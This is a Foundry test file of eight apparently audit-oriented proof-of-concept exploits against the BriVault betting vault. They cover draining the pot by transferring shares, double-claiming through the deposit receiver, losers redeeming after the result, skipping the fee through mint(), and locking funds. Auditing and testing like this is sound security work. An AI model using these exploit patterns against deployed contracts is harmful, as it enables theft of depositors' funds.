// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// SENTRYX hunt tests (27 Nov 2026), BriVault. Reuses BriVaultTest.setUp (fee 1.5%, start +2d, end +33d).
// Run: forge test --match-contract SentryxPoc -vv
// A FAIL means "investigate", not "bug confirmed".

import {BriVaultTest} from "./briVault.t.sol";
import {BriVault} from "../src/briVault.sol";

contract SentryxPocTest is BriVaultTest {
    function _deposit(address user, uint256 amount, address receiver) internal returns (uint256 shares) {
        vm.startPrank(user);
        mockToken.approve(address(briVault), type(uint256).max);
        shares = briVault.deposit(amount, receiver);
        vm.stopPrank();
    }

    function _join(address user, uint256 countryId) internal {
        vm.prank(user);
        briVault.joinEvent(countryId);
    }

    function _setCountries() internal {
        vm.prank(owner);
        briVault.setCountry(countries);
    }

    function _endAndSetWinner(uint256 countryId) internal {
        vm.warp(eventEndDate + 1);
        vm.prank(owner);
        briVault.setWinner(countryId);
    }

    /* 1. Inherited ERC4626 redeem() is not blocked: a LOSER takes their money back after the result */
    function testPocLoserRedeemsAfterLosing() public {
        _setCountries();
        _deposit(user1, 5 ether, user1);
        _join(user1, 0); // winner side
        _deposit(user2, 5 ether, user2);
        _join(user2, 1); // loser side
        _endAndSetWinner(0);

        uint256 before = mockToken.balanceOf(user2);
        uint256 shares = briVault.balanceOf(user2);
        vm.prank(user2);
        briVault.redeem(shares, user2, user2); // OZ ERC4626 redeem, never overridden
        uint256 got = mockToken.balanceOf(user2) - before;
        emit log_named_uint("loser got back", got);
        assertGt(got, 4.9 ether, "loser recovered stake");

        // The winner should get the whole pot (~9.85) but the vault no longer has it.
        vm.prank(user1);
        vm.expectRevert(); // ERC20InsufficientBalance: finalizedVaultAsset is stale
        briVault.withdraw();
    }

    /* 2. Shares are transferable; withdraw() uses balanceOf (live) but totalWinnerShares is a join-time snapshot */
    function testPocShareTransferStealsPot() public {
        _setCountries();
        _deposit(user1, 5 ether, user1);
        _join(user1, 0); // honest winner
        _deposit(user3, 5 ether, user3);
        _join(user3, 0); // attacker, winner side
        _deposit(user2, 5 ether, user2);
        _join(user2, 1); // attacker sybil, loser side
        _endAndSetWinner(0);

        // Loser sybil moves its shares to the winning attacker account.
        uint256 loserShares = briVault.balanceOf(user2); // read BEFORE prank (prank applies to the next call only)
        vm.prank(user2);
        briVault.transfer(user3, loserShares);

        uint256 pot = briVault.finalizedVaultAsset();
        uint256 before = mockToken.balanceOf(user3);
        vm.prank(user3);
        briVault.withdraw();
        uint256 got = mockToken.balanceOf(user3) - before;
        emit log_named_uint("pot", pot);
        emit log_named_uint("attacker got", got);
        assertEq(got, pot, "attacker took the whole pot");

        assertEq(mockToken.balanceOf(address(briVault)), 0, "vault empty");
        vm.prank(user1);
        vm.expectRevert(); // honest winner: vault is empty, transfer fails
        briVault.withdraw();
        assertEq(mockToken.balanceOf(user1), 15 ether, "honest winner lost the 5 deposit");
    }

    /* 3. deposit() credits stakedAsset to `receiver` but mints shares to msg.sender -> double claim */
    function testPocReceiverDoubleClaim() public {
        _deposit(user1, 10 ether, user1); // victim money in the vault

        // Attacker (user2) deposits with receiver = own second address (user3).
        _deposit(user2, 5 ether, user3);
        assertEq(briVault.stakedAsset(user3), 4.925 ether);
        assertGt(briVault.balanceOf(user2), 0, "shares went to msg.sender");

        // Claim 1: user3 cancels and is refunded the stake (burns 0 shares).
        vm.prank(user3);
        briVault.cancelParticipation();
        assertEq(mockToken.balanceOf(user3), 20 ether + 4.925 ether, "refund to receiver");

        // Claim 2: user2 still holds the shares and redeems them.
        uint256 shares = briVault.balanceOf(user2);
        vm.prank(user2);
        briVault.redeem(shares, user2, user2);

        uint256 attackerTotal = mockToken.balanceOf(user2) + mockToken.balanceOf(user3);
        emit log_named_uint("attacker total (start 40e18, paid 5e18)", attackerTotal);
        assertGt(attackerTotal, 40 ether, "attacker ends with more than they started");
        assertLt(mockToken.balanceOf(address(briVault)), 9.85 ether, "victim's stake partly gone");
    }

    /* 4. joinEvent can be called many times: user pushed again, shares counted again -> winners underpaid, funds locked */
    function testPocDuplicateJoinLocksFunds() public {
        _setCountries();
        _deposit(user1, 5 ether, user1);
        _join(user1, 0);
        _join(user1, 0);
        _join(user1, 0); // counted 3 times
        _deposit(user2, 5 ether, user2);
        _join(user2, 0);
        _endAndSetWinner(0);

        vm.prank(user1);
        briVault.withdraw();
        vm.prank(user2);
        briVault.withdraw();
        uint256 locked = mockToken.balanceOf(address(briVault));
        emit log_named_uint("locked forever", locked);
        assertGt(locked, 4 ether, "half of the pot stuck (all winners already withdrew)");
    }

    /* 5. cancelParticipation does not remove the joined shares from the winner count -> funds locked */
    function testPocCancelLeavesSharesCounted() public {
        _setCountries();
        _deposit(user1, 5 ether, user1);
        _join(user1, 0);
        vm.prank(user1);
        briVault.cancelParticipation();
        _deposit(user2, 5 ether, user2);
        _join(user2, 0);
        _endAndSetWinner(0);

        vm.prank(user2);
        briVault.withdraw();
        uint256 locked = mockToken.balanceOf(address(briVault));
        emit log_named_uint("locked forever", locked);
        assertApproxEqAbs(locked, 4.925 ether / 2, 1e6, "only winner got half the pot");
    }

    /* 6. Depositing twice overwrites stakedAsset -> cancel refunds only the last deposit, burns all shares */
    function testPocSecondDepositOverwritesStake() public {
        _deposit(user1, 5 ether, user1);
        _deposit(user1, 5 ether, user1);
        assertEq(briVault.stakedAsset(user1), 4.925 ether, "first deposit forgotten");
        vm.prank(user1);
        briVault.cancelParticipation();
        assertEq(briVault.balanceOf(user1), 0, "all shares burned");
        // Paid 10, fee 0.15, refund only 4.925 -> lost 4.925.
        assertEq(mockToken.balanceOf(user1), 20 ether - 10 ether + 4.925 ether);
        assertEq(mockToken.balanceOf(address(briVault)), 4.925 ether, "user1's own money stuck in vault");
    }

    /* 7. Inherited ERC4626 mint() skips the fee, the minimum and the start-date check */
    function testPocMintBypassesFeeAndDeadline() public {
        vm.warp(eventStartDate + 1); // event started: deposit() must be closed
        vm.startPrank(user4);
        mockToken.approve(address(briVault), type(uint256).max);
        briVault.mint(5 ether, user4);
        vm.stopPrank();
        assertEq(briVault.balanceOf(user4), 5 ether, "minted after start");
        assertEq(mockToken.balanceOf(participationFeeAddress), 0, "no fee paid");
    }

    /* 8. Nobody bet on the winning team -> totalWinnerShares = 0 -> withdraw divides by zero, pot stuck */
    function testPocNoWinnerBetsDivByZero() public {
        _setCountries();
        _deposit(user1, 5 ether, user1);
        _join(user1, 1);
        _endAndSetWinner(0);
        assertEq(briVault.totalWinnerShares(), 0);
        // No one can call withdraw() successfully: losers revert didNotWin, and there are no winners.
        vm.prank(user1);
        vm.expectRevert(BriVault.didNotWin.selector);
        briVault.withdraw();
    }
}
